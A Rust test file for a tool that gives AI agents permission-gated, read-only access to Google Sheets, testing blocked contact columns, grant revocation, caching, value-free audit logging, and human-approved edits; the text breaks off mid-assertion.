use super::backend::memory::Book;
use super::change::CellDiff;
use super::model::{
    Cell, CellRef, Col, ColumnKind, ColumnName, GridSize, Row, RowCount, SpreadsheetId,
    SpreadsheetRef, TabTitle,
};
use super::query::{Counts, Group, RowsPage};
use super::*;
use crate::config::tests::{ID, write_config};
use std::sync::Arc;
use tempfile::TempDir;

const PRIVATE: &str = "1PrIvAtEsHeEtIdXxXxXxXxXxXxXxXxXxXxXxXxXxXxX";
const UNREGISTERED: &str = "1UnReGiStErEdXxXxXxXxXxXxXxXxXxXxXxXxXxXxXxX";

fn id(s: &str) -> SpreadsheetId {
    SpreadsheetId::parse(s).unwrap()
}

fn sheet(s: &str) -> SpreadsheetRef {
    SpreadsheetRef::parse(s).unwrap()
}

fn rows(rows: &[&[Cell]]) -> Vec<Vec<Cell>> {
    rows.iter().map(|r| r.to_vec()).collect()
}

/// Sheet rows 1-7 of Accounts: Email holds contact data, Name is blocked in config.
fn accounts() -> Vec<Vec<Cell>> {
    let t = |s: &str| Cell::from(s);
    let n = Cell::Number;
    rows(&[
        &[
            t("Type"),
            t("Balance"),
            t("Status"),
            t("Email"),
            t("Name"),
            t("Notes"),
        ],
        &[
            t("Litigation"),
            n(-50.0),
            t("Open"),
            t("ann@example.com"),
            t("Ann"),
        ],
        &[
            t("Litigation"),
            n(0.0),
            t("Closed"),
            t("bo@example.com"),
            t("Bo"),
        ],
        &[
            t("Retail"),
            n(-10.0),
            t("Open"),
            t("cy@example.com"),
            t("Cy"),
        ],
        &[
            t("Litigation"),
            n(120.0),
            t("Open"),
            t("di@example.com"),
            t("Di"),
        ],
        &[
            t("litigation"),
            n(-1.0),
            t("open"),
            t("ed@example.com"),
            t("Ed"),
        ],
        &[
            t("Litigation"),
            n(-5.0),
            Cell::Empty,
            t("fi@example.com"),
            t("Fi"),
        ],
    ])
}

struct Fixture {
    dir: TempDir,
    book: Arc<Book>,
}

impl Fixture {
    fn new() -> Self {
        let book = Book::new()
            .with_tab(&id(ID), "Accounts", accounts())
            .with_tab(&id(ID), "Schedule", rows(&[&[Cell::from("When")]]))
            .with_tab(&id(PRIVATE), "Secrets", rows(&[&[Cell::from("Key")]]))
            .with_tab(&id(UNREGISTERED), "Other", rows(&[&[Cell::from("X")]]));
        let fixture = Fixture {
            dir: tempfile::tempdir().unwrap(),
            book: Arc::new(book),
        };
        fixture.configure("read");
        fixture
    }

    fn configure(&self, accounts_grant: &str) {
        write_config(
            self.dir.path(),
            &format!(
                "[[sheet]]\nalias = \"accounts\"\nid = \"{ID}\"\nagent = \"{accounts_grant}\"\n\
                 blocked_columns = [\"Name\"]\n\n\
                 [[sheet]]\nalias = \"private\"\nid = \"{PRIVATE}\"\nagent = \"none\"\n"
            ),
        );
    }

    fn agent(&self) -> Peek<Agent> {
        Peek::with_memory(Home::at(self.dir.path()), self.book.clone(), Agent)
    }

    fn human(&self) -> Peek<Human> {
        Peek::with_memory(
            Home::at(self.dir.path()),
            self.book.clone(),
            Human::for_test(),
        )
    }
}

fn filter(column: &str, op: OpName, value: Scalar) -> Filter {
    Filter::parse(ColumnName::new(column), op, Some(FilterValue::One(value))).unwrap()
}

fn text(s: &str) -> Scalar {
    Scalar::Text(s.to_owned())
}

fn select(columns: &[&str], limit: Limit, cursor: Option<Cursor>) -> Shape {
    Shape::Rows {
        select: columns.iter().copied().map(ColumnName::new).collect(),
        limit,
        cursor,
    }
}

fn on_accounts(filters: Vec<Filter>, shape: Shape) -> Query {
    Query {
        tab: TabTitle::new("Accounts"),
        filters,
        shape,
    }
}

fn page(result: Result<QueryResult, Error>) -> RowsPage {
    match result.unwrap() {
        QueryResult::Rows(p) => p,
        other => panic!("expected rows, got {other:?}"),
    }
}

#[tokio::test]
async fn agent_counts_litigation_accounts_at_or_below_zero_by_status() {
    let f = Fixture::new();
    let q = on_accounts(
        vec![
            filter("Type", OpName::Eq, text("Litigation")),
            filter("Balance", OpName::Le, Scalar::Number(0.0)),
        ],
        Shape::Count {
            group_by: vec![ColumnName::new("Status")],
        },
    );
    let result = f.agent().query(&sheet("accounts"), q).await.unwrap();
    let status = |cell: Cell| vec![(ColumnName::new("Status"), cell)];
    assert_eq!(
        result,
        QueryResult::Count(Counts {
            total: 4,
            groups: vec![
                Group {
                    key: status("Open".into()),
                    count: 2
                },
                Group {
                    key: status("Closed".into()),
                    count: 1
                },
                Group {
                    key: status(Cell::Empty),
                    count: 1
                },
            ],
        })
    );
}

#[tokio::test]
async fn agents_cannot_select_filter_or_group_by_a_blocked_column() {
    let f = Fixture::new();
    let agent = f.agent();
    let attempts = [
        (
            "select Email",
            on_accounts(vec![], select(&["Type", "Email"], Limit::default(), None)),
        ),
        (
            "filter Email",
            on_accounts(
                vec![filter("Email", OpName::Contains, text("@"))],
                Shape::Count { group_by: vec![] },
            ),
        ),
        (
            "group by Email",
            on_accounts(
                vec![],
                Shape::Count {
                    group_by: vec![ColumnName::new("email")],
                },
            ),
        ),
        (
            "select Name",
            on_accounts(vec![], select(&["Name"], Limit::default(), None)),
        ),
    ];
    for (label, q) in attempts {
        let err = agent.query(&sheet("accounts"), q).await.unwrap_err();
        assert!(matches!(err, Error::ColumnBlocked { .. }), "{label}: {err}");
    }
}

/// Email is blocked by its header and Name by config, so neither is read below row 1. The
/// extent probe spans only the allowed columns not loaded, below the loaded ones' last row.
/// Row 1 and the sniff cover every tab, so a query on another tab reuses them.
#[tokio::test]
async fn agent_column_loads_never_request_blocked_columns() {
    let f = Fixture::new();
    let agent = f.agent();
    let types = on_accounts(vec![], select(&["Type"], Limit::default(), None));
    assert_eq!(
        page(agent.query(&sheet("accounts"), types).await).matched,
        6
    );
    let all_allowed = on_accounts(vec![], select(&[], Limit::default(), None));
    let p = page(agent.query(&sheet("accounts"), all_allowed).await);
    assert_eq!(
        p.columns,
        ["Type", "Balance", "Status", "Notes"].map(ColumnName::new)
    );
    assert_eq!(
        p.rows[0].values,
        [
            Cell::from("Litigation"),
            Cell::Number(-50.0),
            Cell::from("Open"),
            Cell::Empty
        ]
    );
    assert_eq!(
        f.book.calls(),
        [
            "meta",
            "get 'Accounts'!A1:Z1, 'Schedule'!A1:Z1",
            "get 'Accounts'!A2:C201, 'Accounts'!F2:F201, 'Schedule'!A2:A201",
            "get 'Accounts'!A2:A1000",
            "extent 'Accounts'!B8:C1000, 'Accounts'!F8:F1000",
            "get 'Accounts'!A2:C1000, 'Accounts'!F2:F1000",
        ]
    );
}

#[tokio::test]
async fn humans_read_every_column() {
    let f = Fixture::new();
    let q = on_accounts(
        vec![filter("Name", OpName::Eq, text("bo"))],
        select(&["Email"], Limit::default(), None),
    );
    let p = page(f.human().query(&sheet("accounts"), q).await);
    assert_eq!(
        p.rows,
        [query::RowValues {
            row: Row(2),
            values: vec![Cell::from("bo@example.com")]
        }]
    );
}

#[tokio::test]
async fn agents_see_only_registered_readable_sheets() {
    let f = Fixture::new();
    let agent = f.agent();
    let aliases = |listed: Vec<Listed>| {
        listed
            .into_iter()
            .map(|l| l.alias.to_string())
            .collect::<Vec<_>>()
    };
    assert_eq!(aliases(agent.list().unwrap()), ["accounts"]);
    assert_eq!(aliases(f.human().list().unwrap()), ["accounts", "private"]);
    for denied in [PRIVATE, UNREGISTERED] {
        assert!(
            matches!(
                agent.describe(&sheet(denied)).await,
                Err(Error::Unavailable)
            ),
            "{denied}"
        );
    }
    let err = agent.describe(&sheet("private")).await.unwrap_err();
    assert_eq!(
        err.to_string(),
        "no spreadsheet registered as \"private\". Registered: \"accounts\""
    );
    assert!(f.book.calls().is_empty(), "denials never reach Google");
    let human = f.human().describe(&sheet(UNREGISTERED)).await.unwrap();
    assert_eq!(human.tabs[0].title, TabTitle::new("Other"));
    f.configure("propose");
    assert_eq!(
        aliases(agent.list().unwrap()),
        ["accounts"],
        "propose includes read"
    );
}

#[tokio::test]
async fn revoking_a_grant_reaches_a_running_agent_on_its_next_call() {
    let f = Fixture::new();
    let agent = f.agent();
    agent.describe(&sheet(ID)).await.unwrap();
    f.configure("none");
    assert!(matches!(
        agent.describe(&sheet(ID)).await,
        Err(Error::Unavailable)
    ));
    assert!(agent.list().unwrap().is_empty());
}

/// `peek sheet block` while `peek mcp` runs: the next call, inside the 30 seconds the gate is
/// cached for, finds the column blocked and requests none of its values.
#[tokio::test(start_paused = true)]
async fn a_block_reaches_a_running_agent_on_its_next_call() {
    let f = Fixture::new();
    let agent = f.agent();
    let status = || on_accounts(vec![], select(&["Status"], Limit::default(), None));
    agent.describe(&sheet("accounts")).await.unwrap();
    page(agent.query(&sheet("accounts"), status()).await);
    write_config(
        f.dir.path(),
        &format!(
            "[[sheet]]\nalias = \"accounts\"\nid = \"{ID}\"\nagent = \"read\"\n\
             blocked_columns = [\"Name\", \"Status\"]\n"
        ),
    );
    let before = f.book.value_reads().len();
    assert!(matches!(
        agent.query(&sheet("accounts"), status()).await,
        Err(Error::ColumnBlocked {
            reason: BlockReason::Configured,
            ..
        })
    ));
    let book = agent.describe(&sheet("accounts")).await.unwrap();
    assert_eq!(
        book.tabs[0].columns[2].access,
        ColumnAccess::Blocked(BlockReason::Configured)
    );
    let status_col = Col(2);
    for read in &f.book.value_reads()[before..] {
        let (top, bottom) = (read.rect.top_left(), read.rect.bottom_right());
        assert!(
            !(top.col..=bottom.col).contains(&status_col) || bottom.row.0 == 0,
            "{read} reads Status below its header after the block"
        );
    }
}

/// Google allows about 60 read requests a minute. An agent's usual run, list_tabs and
/// get_headers (a describe each), then counts by two columns and the first again, reads each
/// thing once: the describe is reused, and so are the tab's gate and each loaded column.
#[tokio::test]
async fn an_agent_session_reads_each_thing_from_google_once() {
    let f = Fixture::new();
    let agent = f.agent();
    agent.describe(&sheet("accounts")).await.unwrap();
    assert_eq!(f.book.calls().len(), 5, "{:?}", f.book.calls());
    agent.describe(&sheet("accounts")).await.unwrap();
    let by = |column: &str| {
        on_accounts(
            vec![],
            Shape::Count {
                group_by: vec![ColumnName::new(column)],
            },
        )
    };
    for column in ["Status", "Type", "Status"] {
        agent.query(&sheet("accounts"), by(column)).await.unwrap();
    }
    assert_eq!(
        f.book.calls()[5..],
        ["get 'Accounts'!C2:C1000", "get 'Accounts'!A2:A1000"],
        "describe counted the rows, so no count probes for them"
    );
}

#[tokio::test]
async fn describe_reports_counts_kinds_and_blocks_in_five_requests() {
    let f = Fixture::new();
    let book = f.agent().describe(&sheet("accounts")).await.unwrap();
    assert_eq!(
        f.book.calls(),
        [
            "meta",
            "get 'Accounts'!A1:Z1, 'Schedule'!A1:Z1",
            "get 'Accounts'!A2:C201, 'Accounts'!F2:F201, 'Schedule'!A2:A201",
            "get 'Accounts'!A2:C1000, 'Accounts'!F2:F1000, 'Schedule'!A2:A1000",
            "formats 'Accounts'!A2:Z6, 'Schedule'!A2:Z6"
        ]
    );
    f.human().describe(&sheet("accounts")).await.unwrap();
    assert_eq!(
        f.book.calls()[5..],
        [
            "meta",
            "get 'Accounts'!A1:Z1000, 'Schedule'!A1:Z1000",
            "formats 'Accounts'!A2:Z6, 'Schedule'!A2:Z6"
        ],
        "a human's describe reads each tab whole"
    );
    let accounts = &book.tabs[0];
    assert_eq!(
        (accounts.data_rows, accounts.grid),
        (
            RowCount::Exact(6),
            GridSize {
                rows: 1000,
                cols: 26
            }
        )
    );
    let access: Vec<_> = accounts
        .columns
        .iter()
        .map(|c| (c.name.as_str(), c.access))
        .collect();
    assert_eq!(
        access,
        [
            ("Type", ColumnAccess::Open(ColumnKind::Text)),
            ("Balance", ColumnAccess::Open(ColumnKind::Number)),
            ("Status", ColumnAccess::Open(ColumnKind::Text)),
            ("Email", ColumnAccess::Blocked(BlockReason::ContactHeader)),
            ("Name", ColumnAccess::Blocked(BlockReason::Configured)),
            ("Notes", ColumnAccess::Open(ColumnKind::Empty)),
        ]
    );
    assert_eq!(book.tabs[1].data_rows, RowCount::Exact(0));
    let human = f.human().describe(&sheet("accounts")).await.unwrap();
    let access: Vec<_> = human.tabs[0].columns.iter().map(|c| c.access).collect();
    assert_eq!(
        access[3..5],
        [
            ColumnAccess::AgentsBlocked {
                kind: ColumnKind::Text,
                reason: BlockReason::ContactHeader
            },
            ColumnAccess::AgentsBlocked {
                kind: ColumnKind::Text,
                reason: BlockReason::Configured
            },
        ],
        "a human sees the kind and what agents are kept from"
    );
}

/// A date format alone does not make a column a date column: its values must be numbers.
#[tokio::test]
async fn numeric_columns_formatted_as_dates_are_dates() {
    let f = Fixture::new();
    let t = |s: &str| Cell::from(s);
    let tab = rows(&[
        &[t("Opened"), t("Type"), t("Balance")],
        &[Cell::Number(45_292.0), t("Retail"), Cell::Number(-5.0)],
    ]);
    let book = Book::new()
        .with_tab(&id(ID), "Accounts", tab)
        .with_date_columns(&id(ID), "Accounts", &[0, 1]);
    let human = Peek::with_memory(Home::at(f.dir.path()), Arc::new(book), Human::for_test());
    let described = human.describe(&sheet(ID)).await.unwrap();
    let kinds: Vec<_> = described.tabs[0]
        .columns
        .iter()
        .map(|c| (c.name.as_str(), c.access))
        .collect();
    assert_eq!(
        kinds,
        [
            ("Opened", ColumnAccess::Open(ColumnKind::Date)),
            ("Type", ColumnAccess::Open(ColumnKind::Text)),
            ("Balance", ColumnAccess::Open(ColumnKind::Number)),
        ]
    );
}

/// A human's describe scans 5,000 rows and an agent's sniff reads 200, so the human's "blocked
/// for agents" is judged on the agent's rows: an email in row 252 of a sparse column blocks
/// nothing, and one in row 102 blocks the column for both.
#[tokio::test]
async fn a_human_is_told_the_blocks_agents_get() {
    let f = Fixture::new();
    let mut tab = vec![vec![
        Cell::from("Type"),
        Cell::from("Late"),
        Cell::from("Early"),
    ]];
    for i in 0..300 {
        let email = |at: usize| match i == at {
            true => Cell::from("ann@example.com"),
            false => Cell::Empty,
        };
        tab.push(vec![Cell::from("x"), email(250), email(100)]);
    }
    let book = Arc::new(Book::new().with_tab(&id(ID), "Accounts", tab));
    let accesses = |book: Workbook| -> Vec<ColumnAccess> {
        book.tabs[0].columns.iter().map(|c| c.access).collect()
    };
    let human = Peek::with_memory(Home::at(f.dir.path()), book.clone(), Human::for_test());
    let agent = Peek::with_memory(Home::at(f.dir.path()), book, Agent);
    let text = ColumnKind::Text;
    assert_eq!(
        accesses(human.describe(&sheet("accounts")).await.unwrap()),
        [
            ColumnAccess::Open(text),
            ColumnAccess::Open(text),
            ColumnAccess::AgentsBlocked {
                kind: text,
                reason: BlockReason::EmailValues
            },
        ]
    );
    assert_eq!(
        accesses(agent.describe(&sheet("accounts")).await.unwrap()),
        [
            ColumnAccess::Open(text),
            ColumnAccess::Open(text),
            ColumnAccess::Blocked(BlockReason::EmailValues),
        ]
    );
}

#[tokio::test]
async fn describe_counts_at_least_when_the_scan_budget_runs_out() {
    let f = Fixture::new();
    let tall = |n: usize| {
        let mut rows = vec![vec![Cell::from("N")]];
        rows.extend((0..n).map(|i| vec![Cell::Number(i as f64)]));
        rows
    };
    let book = Book::new()
        .with_tab(&id(ID), "Exact", tall(5_000))
        .with_tab(&id(ID), "Tall", tall(5_001));
    let human = Peek::with_memory(Home::at(f.dir.path()), Arc::new(book), Human::for_test());
    let counts: Vec<_> = human
        .describe(&sheet(ID))
        .await
        .unwrap()
        .tabs
        .iter()
        .map(|t| t.data_rows)
        .collect();
    assert_eq!(counts, [RowCount::Exact(5_000), RowCount::AtLeast(5_000)]);
}

/// The live sheet heads two columns "type". The second is `type (C)` in describe, in a query,
/// and in its answer.
#[tokio::test]
async fn a_repeated_header_is_reachable_by_its_column_letter() {
    let f = Fixture::new();
    let t = |s: &str| Cell::from(s);
    let tab = rows(&[
        &[t("type"), t("Amount"), t("type")],
        &[t("Monthly"), Cell::Number(5.0), t("Card")],
        &[t("Weekly"), Cell::Number(7.0), t("Card")],
    ]);
    let book = Arc::new(Book::new().with_tab(&id(ID), "Accounts", tab));
    let agent = Peek::with_memory(Home::at(f.dir.path()), book, Agent);
    let described = agent.describe(&sheet("accounts")).await.unwrap();
    let names: Vec<_> = described.tabs[0]
        .columns
        .iter()
        .map(|c| (c.name.as_str(), c.col))
        .collect();
    assert_eq!(
        names,
        [("type", Col(0)), ("Amount", Col(1)), ("type (C)", Col(2))]
    );
    let by_second = on_accounts(
        vec![],
        Shape::Count {
            group_by: vec![ColumnName::new("type (c)")],
        },
    );
    let Ok(QueryResult::Count(counts)) = agent.query(&sheet("accounts"), by_second).await else {
        panic!("a count by the second type column")
    };
    assert_eq!(
        counts.groups,
        [Group {
            key: vec![(ColumnName::new("type (C)"), t("Card"))],
            count: 2
        }]
    );
}

/// A block saved as `Ref (C)` still holds after a column is inserted at A, which renames that
/// column `Ref (D)`: every column headed Ref is blocked, and none is read below its header.
#[tokio::test]
async fn a_block_under_a_repeats_name_survives_a_column_insert() {
    let f = Fixture::new();
    write_config(
        f.dir.path(),
        &format!(
            "[[sheet]]\nalias = \"accounts\"\nid = \"{ID}\"\nagent = \"read\"\n\
             blocked_columns = [\"Ref (C)\"]\n"
        ),
    );
    let t = |s: &str| Cell::from(s);
    let tab = rows(&[
        &[t("Region"), t("Ref"), t("Amount"), t("Ref")],
        &[t("North"), t("a"), t("1"), t("SECRET")],
    ]);
    let book = Arc::new(Book::new().with_tab(&id(ID), "Accounts", tab));
    let agent = Peek::with_memory(Home::at(f.dir.path()), book.clone(), Agent);
    let all = on_accounts(vec![], select(&[], Limit::default(), None));
    let p = page(agent.query(&sheet("accounts"), all).await);
    assert_eq!(p.columns, ["Region", "Amount"].map(ColumnName::new));
    for read in book.value_reads() {
        let (top, bottom) = (read.rect.top_left(), read.rect.bottom_right());
        let refs = [Col(1), Col(3)]
            .iter()
            .any(|c| (top.col..=bottom.col).contains(c));
        assert!(!refs || bottom.row.0 == 0, "{read} reads a Ref column");
    }
}

/// Describe's count of a tab longer than its scan is a lower bound, so a count after it probes
/// only the rows below the scan.
#[tokio::test]
async fn a_count_after_describe_probes_only_past_the_scan() {
    let f = Fixture::new();
    let mut tall = vec![vec![Cell::from("N")]];
    tall.extend((0..5_003).map(|i| vec![Cell::Number(i as f64)]));
    let book = Arc::new(Book::new().with_tab(&id(ID), "Accounts", tall));
    let agent = Peek::with_memory(Home::at(f.dir.path()), book.clone(), Agent);
    let described = agent.describe(&sheet("accounts")).await.unwrap();
    assert_eq!(described.tabs[0].data_rows, RowCount::AtLeast(5_000));
    let bare = on_accounts(vec![], Shape::Count { group_by: vec![] });
    let Ok(QueryResult::Count(counts)) = agent.query(&sheet("accounts"), bare).await else {
        panic!("a bare count")
    };
    assert_eq!(counts.total, 5_003);
    assert_eq!(
        book.calls().last().map(String::as_str),
        Some("extent 'Accounts'!A5002:A5004")
    );
}

#[tokio::test]
async fn a_missing_tab_suggests_the_closest_title() {
    let f = Fixture::new();
    let q = Query {
        tab: TabTitle::new("Acounts"),
        filters: vec![],
        shape: Shape::Count { group_by: vec![] },
    };
    let err = f.agent().query(&sheet("accounts"), q).await.unwrap_err();
    assert_eq!(
        err.to_string(),
        "tab not found: \"Acounts\". Did you mean \"Accounts\"? Tabs: \"Accounts\", \"Schedule\""
    );
}

#[tokio::test]
async fn a_described_workbook_finds_tabs_as_queries_do() {
    let f = Fixture::new();
    let book = f.agent().describe(&sheet("accounts")).await.unwrap();
    let found = book.tab(&TabTitle::new("ACCOUNTS")).unwrap();
    assert_eq!(found.title, TabTitle::new("Accounts"));
    assert_eq!(
        book.tab(&TabTitle::new("Shedule")).unwrap_err().to_string(),
        "tab not found: \"Shedule\". Did you mean \"Schedule\"? Tabs: \"Accounts\", \"Schedule\""
    );
}

#[tokio::test]
async fn an_unshared_sheet_names_the_service_account() {
    let f = Fixture::new();
    let missing = "1NoSuChShEeTxXxXxXxXxXxXxXxXxXxXxXxXxXxXxXxXx";
    let err = f.human().describe(&sheet(missing)).await.unwrap_err();
    assert_eq!(
        err.to_string(),
        "spreadsheet not shared with peek-bot@acme.iam.gserviceaccount.com (or it does not exist). \
         Share it from the Sheets UI"
    );
    assert_eq!(
        f.human().service_account().to_string(),
        "peek-bot@acme.iam.gserviceaccount.com"
    );
}

/// The browser edit is invisible while the snapshot is cached, and expires the cursor once the
/// cache does.
#[tokio::test(start_paused = true)]
async fn a_cursor_expires_when_the_tab_changes_between_pages() {
    let f = Fixture::new();
    let agent = f.agent();
    let q = |cursor| on_accounts(vec![], select(&["Type"], Limit::new(2), cursor));
    let first = page(agent.query(&sheet("accounts"), q(None)).await);
    let second = page(agent.query(&sheet("accounts"), q(first.next.clone())).await);
    assert_eq!(second.rows[0].row, Row(3));
    f.book.set(
        &id(ID),
        "Accounts",
        CellRef {
            row: Row(1),
            col: Col(0),
        },
        Cell::from("Retail"),
    );
    let cached = page(agent.query(&sheet("accounts"), q(first.next.clone())).await);
    assert_eq!(cached.rows, second.rows);
    tokio::time::advance(std::time::Duration::from_secs(31)).await;
    assert!(matches!(
        agent.query(&sheet("accounts"), q(first.next)).await,
        Err(Error::CursorExpired)
    ));
}

/// The TUI jumps straight to any page: a cursor moved to another offset reads from there, and
/// still expires with the snapshot it came from.
#[tokio::test(start_paused = true)]
async fn a_cursor_moved_to_another_offset_reads_from_there() {
    let f = Fixture::new();
    let human = f.human();
    let q = |cursor| on_accounts(vec![], select(&["Type"], Limit::new(2), cursor));
    let anchor = page(human.query(&sheet("accounts"), q(None)).await)
        .next
        .unwrap();
    let last = page(human.query(&sheet("accounts"), q(Some(anchor.at(4)))).await);
    let shown: Vec<_> = last.rows.iter().map(|r| r.row.number()).collect();
    assert_eq!((shown, last.next), (vec![6, 7], None));
    f.book
        .set(&id(ID), "Accounts", at("A2"), Cell::from("Retail"));
    tokio::time::advance(std::time::Duration::from_secs(31)).await;
    assert!(matches!(
        human.query(&sheet("accounts"), q(Some(anchor.at(2)))).await,
        Err(Error::CursorExpired)
    ));
}

fn column_loads(book: &Book) -> usize {
    book.calls()
        .iter()
        .filter(|c| c.starts_with("get 'Accounts'!A2:"))
        .count()
}

#[tokio::test(start_paused = true)]
async fn a_loaded_tab_is_reused_for_30_seconds_and_dropped_by_a_write() {
    let f = Fixture::new();
    let human = f.human();
    let by_status = || {
        on_accounts(
            vec![filter("Type", OpName::Eq, text("litigation"))],
            Shape::Count {
                group_by: vec![ColumnName::new("Status")],
            },
        )
    };
    let total = |r: Result<QueryResult, Error>| match r.unwrap() {
        QueryResult::Count(c) => c.total,
        other => panic!("{other:?}"),
    };
    assert_eq!(total(human.query(&sheet("accounts"), by_status()).await), 5);
    assert_eq!(total(human.query(&sheet("accounts"), by_status()).await), 5);
    assert_eq!(column_loads(&f.book), 1, "the second query reused the load");

    let edit = Edit::Update {
        tab: TabTitle::new("Accounts"),
        at: at("A4"),
        values: cells(&[&[Cell::from("Litigation")]]),
    };
    let p = human.propose(&sheet("accounts"), edit).await.unwrap();
    human.apply(&p).await.unwrap();
    assert_eq!(total(human.query(&sheet("accounts"), by_status()).await), 6);
    assert_eq!(
        column_loads(&f.book),
        2,
        "the write dropped the cached load"
    );

    tokio::time::advance(std::time::Duration::from_secs(31)).await;
    human.query(&sheet("accounts"), by_status()).await.unwrap();
    assert_eq!(column_loads(&f.book), 3, "an expired load is read again");
}

fn audit_lines(f: &Fixture) -> Vec<serde_json::Value> {
    let path = f.dir.path().join("audit.jsonl");
    std::fs::read_to_string(path)
        .unwrap_or_default()
        .lines()
        .map(|l| serde_json::from_str(l).unwrap())
        .collect()
}

#[tokio::test]
async fn agent_reads_are_audited_by_name_and_count_never_by_value() {
    let f = Fixture::new();
    let agent = f.agent();
    agent.describe(&sheet("accounts")).await.unwrap();
    let q = on_accounts(
        vec![filter("Type", OpName::Eq, text("Litigation"))],
        select(&["Status", "Balance"], Limit::new(2), None),
    );
    agent.query(&sheet("accounts"), q).await.unwrap();
    let lines = audit_lines(&f);
    assert_eq!(lines.len(), 2);
    assert_eq!(lines[0]["event"], "describe");
    assert_eq!(lines[0]["who"], "agent");
    assert_eq!(lines[0]["tabs"], 2);
    let query = &lines[1];
    assert_eq!(
        (&query["event"], &query["sheet"], &query["tab"]),
        (&"query".into(), &ID.into(), &"Accounts".into())
    );
    assert_eq!(
        query["columns"],
        serde_json::json!(["Type", "Status", "Balance"])
    );
    assert_eq!((&query["rows"], &query["returned"]), (&5.into(), &2.into()));
    let raw = std::fs::read_to_string(f.dir.path().join("audit.jsonl")).unwrap();
    for value in ["Litigation", "Open", "example.com", "-50"] {
        assert!(
            !raw.contains(value),
            "the log holds no cell values: {value}"
        );
    }
    let mode = std::os::unix::fs::MetadataExt::mode(
        &std::fs::metadata(f.dir.path().join("audit.jsonl")).unwrap(),
    );
    assert_eq!(mode & 0o777, 0o600);

    f.human().describe(&sheet("accounts")).await.unwrap();
    assert_eq!(audit_lines(&f).len(), 2, "human reads are not logged");
}

/// A write that fails, as one that times out, may still have landed, so a failed apply drops
/// what was cached for the sheet as every other outcome does.
#[tokio::test]
async fn a_failed_apply_drops_the_sheets_cache() {
    let f = Fixture::new();
    let human = f.human();
    let types = || on_accounts(vec![], select(&["Type"], Limit::default(), None));
    page(human.query(&sheet("accounts"), types()).await);
    let edit = Edit::Update {
        tab: TabTitle::new("Accounts"),
        at: at("A2"),
        values: cells(&[&[Cell::from("Retail")]]),
    };
    let p = human.propose(&sheet("accounts"), edit).await.unwrap();
    std::fs::create_dir(f.dir.path().join("audit.jsonl")).unwrap();
    human.apply(&p).await.unwrap_err();
    let loads = column_loads(&f.book);
    page(human.query(&sheet("accounts"), types()).await);
    assert_eq!(column_loads(&f.book), loads + 1, "the load was read again");
}

#[tokio::test]
async fn a_write_whose_audit_line_fails_is_never_sent() {
    let f = Fixture::new();
    let human = f.human();
    let edit = || Edit::Update {
        tab: TabTitle::new("Accounts"),
        at: at("B2"),
        values: cells(&[&[Cell::Number(1.0)]]),
    };
    let p = human.propose(&sheet("accounts"), edit()).await.unwrap();
    let log = f.dir.path().join("audit.jsonl");
    std::fs::create_dir(&log).unwrap();
    let err = human.apply(&p).await.unwrap_err();
    assert!(matches!(err, Error::Audit(_)), "{err}");
    assert_eq!(puts(&f.book), 0);

    std::fs::remove_dir(&log).unwrap();
    assert_eq!(
        human.apply(&p).await.unwrap(),
        ApplyOutcome::Applied { cells: 1 }
    );
    let lines = audit_lines(&f);
    assert_eq!(
        (&lines[0]["event"], &lines[0]["who"], &lines[0]["range"]),
        (&"write".into(), &"human".into(), &"'Accounts'!B2".into())
    );
    assert_eq!(lines[0]["change"], p.id().to_string());
}

#[tokio::test]
async fn an_agent_process_cannot_write_even_through_the_backend() {
    let f = Fixture::new();
    let target = Range {
        tab: TabTitle::new("Accounts"),
        rect: model::Rect::new(
            CellRef {
                row: Row(1),
                col: Col(0),
            },
            1,
            1,
        )
        .unwrap(),
    };
    let block = model::Block::from_rows(vec![vec![Cell::from("x")]]).unwrap();
    let agent = f.agent();
    assert!(matches!(
        agent
            .sheets
            .put(&id(ID), &target, &block, model::WriteMode::Raw)
            .await,
        Err(Error::ReadOnly)
    ));
    assert!(f.book.calls().is_empty());
    assert_eq!(
        f.human()
            .sheets
            .put(&id(ID), &target, &block, model::WriteMode::Raw)
            .await
            .unwrap(),
        1
    );
    assert_eq!(f.book.calls(), ["put 'Accounts'!A2"]);
}

fn at(a1: &str) -> CellRef {
    CellRef::parse(a1).unwrap()
}

fn cells(rows: &[&[Cell]]) -> model::Block {
    model::Block::from_rows(rows.iter().map(|r| r.to_vec()).collect()).unwrap()
}

fn puts(book: &Book) -> usize {
    book.calls().iter().filter(|c| c.starts_with("put")).count()
}

#[tokio::test]
async fn a_human_edit_shows_its_diff_then_applies_once() {
    let f = Fixture::new();
    let human = f.human();
    let edit = Edit::Update {
        tab: TabTitle::new("Accounts"),
        at: at("B3"),
        values: cells(&[&[Cell::Number(5.0)]]),
    };
    let p = human.propose(&sheet("accounts"), edit).await.unwrap();
    assert_eq!(
        p.diff(),
        [CellDiff {
            at: at("B3"),
            before: Cell::Number(0.0),
            after: Cell::Number(5.0)
        }]
    );
    assert_eq!(puts(&f.book), 0, "propose writes nothing");
    assert_eq!(
        human.apply(&p).await.unwrap(),
        ApplyOutcome::Applied { cells: 1 }
    );
    assert_eq!(
        f.book.cell(&id(ID), "Accounts", at("B3")),
        Cell::Number(5.0)
    );
    assert_eq!(human.apply(&p).await.unwrap(), ApplyOutcome::AlreadyApplied);
    assert_eq!(
        puts(&f.book),
        1,
        "a replayed apply converges without writing"
    );
}

#[tokio::test]
async fn apply_is_stale_when_the_cell_changed_after_the_proposal() {
    let f = Fixture::new();
    let human = f.human();
    let edit = Edit::Update {
        tab: TabTitle::new("Accounts"),
        at: at("B2"),
        values: cells(&[&[Cell::Number(5.0)]]),
    };
    let p = human.propose(&sheet("accounts"), edit).await.unwrap();
    f.book.set(&id(ID), "Accounts", at("B2"), Cell::Number(6.0));
    let outcome = human.apply(&p).await.unwrap();
    assert_eq!(
        outcome,
        ApplyOutcome::Stale {
            current: cells(&[&[Cell::Number(6.0)]])
        }
    );
    assert_eq!(puts(&f.book), 0);
    assert_eq!(
        f.book.cell(&id(ID), "Accounts", at("B2")),
        Cell::Number(6.0)
    );
}

#[tokio::test]
async fn an_append_lands_below_the_data_and_never_twice() {
    let f = Fixture::new();
    let human = f.human();
    let row = || cells(&[&[Cell::from("Retail"), Cell::Number(7.0), Cell::from("Open")]]);
    let append = || Edit::Append {
        tab: TabTitle::new("Accounts"),
        rows: row(),
    };
    let p = human.propose(&sheet("accounts"), append()).await.unwrap();
    assert_eq!(p.target().to_string(), "'Accounts'!A8:C8");
    assert!(p.diff().iter().all(|d| d.before == Cell::Empty));
    assert_eq!(
        human.apply(&p).await.unwrap(),
        ApplyOutcome::Applied { cells: 3 }
    );
    assert_eq!(human.apply(&p).await.unwrap(), ApplyOutcome::AlreadyApplied);
    assert_eq!(
